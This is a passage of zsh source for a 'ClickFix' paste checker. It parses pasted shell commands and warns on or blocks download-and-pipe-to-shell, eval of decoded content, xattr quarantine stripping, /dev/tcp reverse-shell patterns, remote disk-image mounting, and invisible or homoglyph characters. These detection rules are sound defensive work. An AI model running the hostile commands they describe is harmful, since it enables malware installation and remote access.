    if [[ $mode == module ]] && (( ${CLICKFIX_SAFE_MODULES[(Ie)${(Q)args[i+1]}]} )); then
      tier=warn
    fi
    if (( (incoming & 1) || ((incoming & 4) && stdin_code) )); then
      _cfg_raise $tier 1 "Downloads code from the internet and pipes it straight into ${cw} — it runs without you ever reading it."
    fi
    if (( incoming & 2 )); then
      _cfg_raise $tier 0 "Decodes hidden/obfuscated text and pipes it straight into ${cw} — a classic way to hide the real payload."
    fi
  fi

  if [[ $cw == eval || $mode == inline ]] && (( ! via_xargs )); then
    if [[ -n $input ]]; then
      _cfg_input_flow "$input" $depth
      code_input=$(( REPLY | heredoc_flow ))
    else
      code_input=$incoming
    fi
  fi

  case $cw in
    (echo|printf|print)
      for raw in "${args[@]}"; do
        _cfg_word_flow "$raw" $depth
        (( flow |= (REPLY & 2) | ((REPLY & 5) ? 4 : 0) ))
      done
      ;;
    (cat)
      if (( ! ${#args} )) || [[ ${args[1]} == '-' ]]; then
        _cfg_input_flow "$input" $depth
        flow=$(( REPLY | heredoc_flow ))
      fi
      ;;
    (tee)
      if (( incoming & 7 )); then
        options=1
        for raw in "${args[@]}"; do
          if (( options )); then
            [[ $raw == -- ]] && { options=0; continue; }
            [[ $raw == -?* ]] && continue
          fi
          if [[ $raw == '>'\(*\) ]]; then
            _cfg_process_output "$raw" $depth $incoming
          elif _cfg_file_key "${(Q)raw}"; then
            download_files[$REPLY]=1
          fi
        done
      fi
      ;;
    (eval)
      _cfg_shell_program "Evaluates downloaded or decoded content as shell code." $depth $code_input "${args[@]}"
      ;;
    (git)
      if [[ ${(Q)args[1]} == clone ]]; then
        _cfg_git_clone "${args[@]:1}"
      fi
      ;;
    (cd)
      raw=${args[1]}
      [[ $raw == -- ]] && raw=${args[2]}
      if _cfg_path "${(Q)raw}"; then
        scan_dir=$REPLY
      else
        scan_dir=''
      fi
      ;;
    (python|python[0-9.]##)
      if [[ $mode == module && ${(Q)args[i+1]} == venv ]]; then
        _cfg_make_venv python "${(@)args[i+2,-1]}"
      fi
      ;;
    (uv)
      if [[ ${(Q)args[1]} == venv ]]; then
        _cfg_make_venv uv "${args[@]:1}"
      fi
      ;;
    (virtualenv)
      _cfg_make_venv virtualenv "${args[@]}"
      ;;
  esac

  case $mode in
    (file|inline)
      if [[ $mode == file ]]; then
        _cfg_word_flow "$script" $depth 1
        _cfg_block_flow $REPLY "Runs downloaded or decoded content with ${cw}."
        _cfg_file_run "${(Q)script}"
      elif (( is_shell )); then
        _cfg_shell_program "Runs downloaded or decoded content with ${cw}." $depth $code_input "$script"
      else
        _cfg_word_flow "$script" $depth
        _cfg_block_flow $REPLY "Runs downloaded or decoded content with ${cw}."
      fi
      ;;
    (stdin)
      if (( stdin_code )) && [[ -n $input ]]; then
        if [[ -n $heredoc ]]; then
          (( is_shell )) && _cfg_walk_code "${(Q)heredoc}" $depth 0 "${assignments[@]}"
        else
          _cfg_input_flow "$input" $depth
          _cfg_block_flow $REPLY "Feeds downloaded or decoded content to ${cw} as program input."
          [[ $input != ('<<<'*|'<('*|'=('*) ]] && _cfg_file_run "${(Q)input}" 0
        fi
      fi
      ;;
  esac

  raw=${words[index]}
  word=${(Q)raw}
  if [[ $word == */* ]]; then
    _cfg_file_run "$word"
  elif [[ $cw == (chmod|open|installer) ]]; then
    for raw in "${args[@]}"; do
      _cfg_file_run "${(Q)raw}" 0
    done
  fi
  _cfg_word_flow "${words[index]}" $depth
  if [[ -n $inline_reason && ${words[index]} == *"$inline_mark"* ]]; then
    _cfg_block_flow $REPLY "$inline_reason"
  else
    _cfg_block_flow $REPLY "Runs downloaded or decoded content as a command."
  fi

  if (( from_net )); then
    flow=1
    _cfg_download "$cw" "${args[@]}"
  fi
  _cfg_is_decoder "$cw" && flow=2

  if (( (incoming | flow) & 7 )) && [[ $output == '>'\(*\) ]]; then
    _cfg_process_output "$output" $depth $(( incoming | flow ))
  elif (( from_net )) && _cfg_file_key "${(Q)output}"; then
    download_files[$REPLY]=1
  fi
  [[ -n $output && ${(Q)output} != '-' ]] && flow=0

  (( is_interp )) && _cfg_inline_rules "$cw" "${(j: :)@}"
  REPLY=$flow
}

_cfg_input_flow() {
  local input=$1
  REPLY=0
  case $input in
    ('<<<'*) _cfg_word_flow "${input#<<<}" "$2" ;;
    ('<('*|'=('*) _cfg_word_flow "$input" "$2" 1 ;;
  esac
}

_cfg_process_output() {
  _cfg_walk_code "${1[3,-2]}" "$2" "$3"
}

# Walk one lexical level at a time. A group is one pipeline stage at its
# parent level; substitutions are already single words from zsh's lexer.
_cfg_walk() {
  local -i depth=$1 stdin_flow=$2
  shift 2
  local -a stage closers words
  local token input output
  local -i incoming=$stdin_flow total=0 end group_flow function_body=0
  REPLY=0
  if (( depth > 12 )); then
    _cfg_raise warn 0 "Shell nesting exceeds the depth this checker can inspect."
    return 0
  fi

  for token in "$@" ';'; do
    if (( ${#closers} )); then
      if [[ $token == ${closers[-1]} ]]; then
        closers[-1]=()
        (( ${#closers} )) || end=$(( ${#stage} + 1 ))
      elif [[ $token == '(' ]]; then
        closers+=( ')' )
      elif [[ $token == '{' && ${stage[-1]} == ('('|';'|'&&'|'||'|'|'|'|&'|'{'|'()'|then|do|else|if|elif|while|until|'!'|time|noglob) ]]; then
        closers+=( '}' )
      fi
      stage+=( "$token" )
      continue
    fi
    if (( ${#stage} == 1 )) && [[ $token == '()' && ${stage[1]} == [A-Za-z_][A-Za-z0-9_]# ]]; then
      stage=()
      function_body=1
      continue
    fi
    if (( ! ${#stage} )); then
      case $token in
        (then|do|else|if|elif|while|until|'!'|time|noglob|fi|done|esac) continue ;;
        ('(') closers+=( ')' ) ;;
        ('{') closers+=( '}' ) ;;
      esac
    fi
    case $token in
      (';'|'&&'|'||'|'&'|'|'|'|&'|')'|'}')
        (( ${#stage} )) || continue
        if (( end )); then
          if (( function_body )); then
            _cfg_subshell $(( depth + 1 )) 0 "${(@)stage[2,end-1]}"
            REPLY=0
          elif [[ ${stage[1]} == '(' ]]; then
            _cfg_subshell $(( depth + 1 )) $incoming "${(@)stage[2,end-1]}"
          else
            _cfg_walk $(( depth + 1 )) $incoming "${(@)stage[2,end-1]}"
          fi
          if (( REPLY && end < ${#stage} )); then
            group_flow=$REPLY
            input=''
            output=''
            words=()
            _cfg_redirections "${(@)stage[end+1,-1]}"
            if [[ $output == '>'\(*\) ]]; then
              _cfg_process_output "$output" $depth $group_flow
            elif (( group_flow & 1 )) && _cfg_file_key "${(Q)output}"; then
              download_files[$REPLY]=1
            fi
            REPLY=$group_flow
          fi
        else
          _cfg_stage $depth $incoming "${stage[@]}"
        fi
        incoming=$(( incoming | REPLY ))
        stage=()
        end=0
        function_body=0
        if [[ $token != ('|'|'|&') ]]; then
          (( total |= incoming ))
          incoming=$stdin_flow
        fi
        ;;
      (*) stage+=( "$token" ) ;;
    esac
  done
  REPLY=$total
}

_cfg_classify() {
  local buf=$1
  local -i mask_heredocs=$2 _cfg_waivable_only=1
  CLICKFIX_VERDICT=silent
  CLICKFIX_REASONS=()
  CLICKFIX_HOSTS=()
  CLICKFIX_HIGH_RISK=0

  [[ -z ${buf//[[:space:]]/} ]] && return 0

  local REPLY clean unq inline_reason='' inline_mark=__clickfix@expanded_
  local -a lexed
  while [[ $buf == *"$inline_mark"* ]]; do inline_mark+=_; done
  _cfg_lex "$buf"
  clean=${(j: :)lexed}
  _cfg_unquoted_text "$clean"
  unq=$REPLY

  # ---- host inventory --------------------------------------------------
  local -a urls
  urls=( ${(f)"$(_cfg_urls "$clean")"} )
  local u h risky
  for u in $urls; do
    [[ -z $u ]] && continue
    h=$(_cfg_host "$u")
    [[ -n $h ]] && CLICKFIX_HOSTS+=( "$h" )
    for risky in $CLICKFIX_HIGH_RISK_HOSTS; do
      if [[ $h == ${(L)risky} || $h == *.${(L)risky} ]]; then
        CLICKFIX_HIGH_RISK=1
      fi
    done
  done

  local scan_dir=$PWD
  local -A download_vars download_files clone_dirs venv_dirs
  _cfg_walk 0 0 "${lexed[@]}"

  # ---- whole-buffer rules ---------------------------------------------

  # RULE F1 — stripping the quarantine attribute. This is the "right-click
  # Open / it says the app is damaged" instruction, and it is the user
  # manually disarming Gatekeeper. Never legitimate in a pasted command.
  if [[ $unq == *'xattr'* ]] && [[ $clean == *(-c|-cr|-rc|-d|--delete|--clear)* ]]; then
    if [[ $clean == *'com.apple.quarantine'* || $clean == *(-c|-cr|-rc)[[:space:]]* ]]; then
      _cfg_raise block 0 "Strips macOS quarantine flags (xattr) — this manually disables Gatekeeper on a downloaded file."
    fi
  fi

  # RULE F2 — /dev/tcp or /dev/udp reverse shell. Only when UNQUOTED, so
  # `git commit -m "note about /dev/tcp/host/9000"` does not fire.
  if [[ $unq =~ '/dev/(tcp|udp)/[0-9a-zA-Z._-]+/[0-9]+' ]]; then
    _cfg_raise block 0 "Opens a raw network socket via /dev/tcp — this is a reverse-shell shape."
  fi

  # RULE F3 — mounting a remote or temp disk image, the delivery step in
  # current macOS stealer campaigns. Legitimate often enough to be 'warn'.
  if [[ $clean == *'hdiutil'*'attach'* ]] && [[ $clean == *(http://|https://|/tmp/|/var/folders/)* ]]; then
    _cfg_raise warn 0 "Mounts a disk image fetched from the internet or staged in a temp directory."
  fi

  # RULE G — invisible or look-alike characters. Zero-width and bidi controls
  # have no legitimate place in a shell command, and Cyrillic homoglyphs in
  # decoy comments are standard ClickFix tradecraft.
  if [[ $buf == *$'\u200b'* || $buf == *$'\u200c'* || $buf == *$'\u200d'* \
     || $buf == *$'\ufeff'* || $buf == *$'\u202a'* || $buf == *$'\u202b'* \
     || $buf == *$'\u202c'* || $buf == *$'\u202d'* || $buf == *$'\u202e'* \
     || $buf == *$'\u2066'* || $buf == *$'\u2067'* || $buf == *$'\u2068'* \
     || $buf == *$'\u2069'* || $buf == *$'\u202f'* ]]; then
    _cfg_raise warn 0 "Contains invisible or direction-changing characters — used to hide what a command really says."
  fi
  # Cyrillic/Greek letters outside any quoted string. Written as a glob range
  # over literal codepoints because zsh's =~ has no \u escape.
  if [[ $unq == *[$'\u0400'-$'\u04ff'$'\u0370'-$'\u03ff']* ]]; then
    _cfg_raise warn 0 "Contains look-alike (Cyrillic/Greek) letters in the command itself — a way to disguise a hostile command as a familiar one."
  fi

  # ---- trusted-installer waiver ---------------------------------------
  # Only applies when EVERY reason raised was waivable and every URL in the
  # buffer resolves to a trusted single-tenant installer or an allowlisted
  # host+path prefix.
  if [[ $CLICKFIX_VERDICT != silent ]] && (( _cfg_waivable_only )) && (( ! CLICKFIX_HIGH_RISK )); then
    if _cfg_all_urls_trusted "$clean"; then
      CLICKFIX_VERDICT=silent
      CLICKFIX_REASONS=()
    fi
  fi
}

# clickfix_check <buffer>
# Sets CLICKFIX_VERDICT, CLICKFIX_REASONS, CLICKFIX_HOSTS, CLICKFIX_HIGH_RISK.
clickfix_check() {
  emulate -L zsh
  setopt local_options no_nomatch extended_glob

  local buf=$1
  local -i saw_heredoc=0
  _cfg_classify "$buf" 0
  if (( saw_heredoc )); then
    local full_verdict=$CLICKFIX_VERDICT
    local -i full_high_risk=$CLICKFIX_HIGH_RISK
    local -a full_reasons=( "${CLICKFIX_REASONS[@]}" ) full_hosts=( "${CLICKFIX_HOSTS[@]}" )

    # Body text can hide later commands from the full lexer. The second
    # pass may raise the verdict, while all full-pass findings still count.
    _cfg_classify "$buf" 1
    if [[ $full_verdict == block || $full_verdict == warn && $CLICKFIX_VERDICT != block ]]; then
      CLICKFIX_VERDICT=$full_verdict
      CLICKFIX_REASONS=( "${full_reasons[@]}" "${CLICKFIX_REASONS[@]}" )
    else
      CLICKFIX_REASONS+=( "${full_reasons[@]}" )
    fi
    CLICKFIX_HOSTS=( "${full_hosts[@]}" "${CLICKFIX_HOSTS[@]}" )
    CLICKFIX_HIGH_RISK=$(( full_high_risk || CLICKFIX_HIGH_RISK ))
  fi

  if (( CLICKFIX_HIGH_RISK )) && [[ $CLICKFIX_VERDICT != silent ]]; then
    CLICKFIX_REASONS+=( "The download is staged on a host commonly used to serve malware payloads." )
  fi
  CLICKFIX_REASONS=( "${(@u)CLICKFIX_REASONS}" )
  CLICKFIX_HOSTS=( "${(@u)CLICKFIX_HOSTS}" )

  [[ $CLICKFIX_VERDICT == silent ]] && return 0
  return 1
}
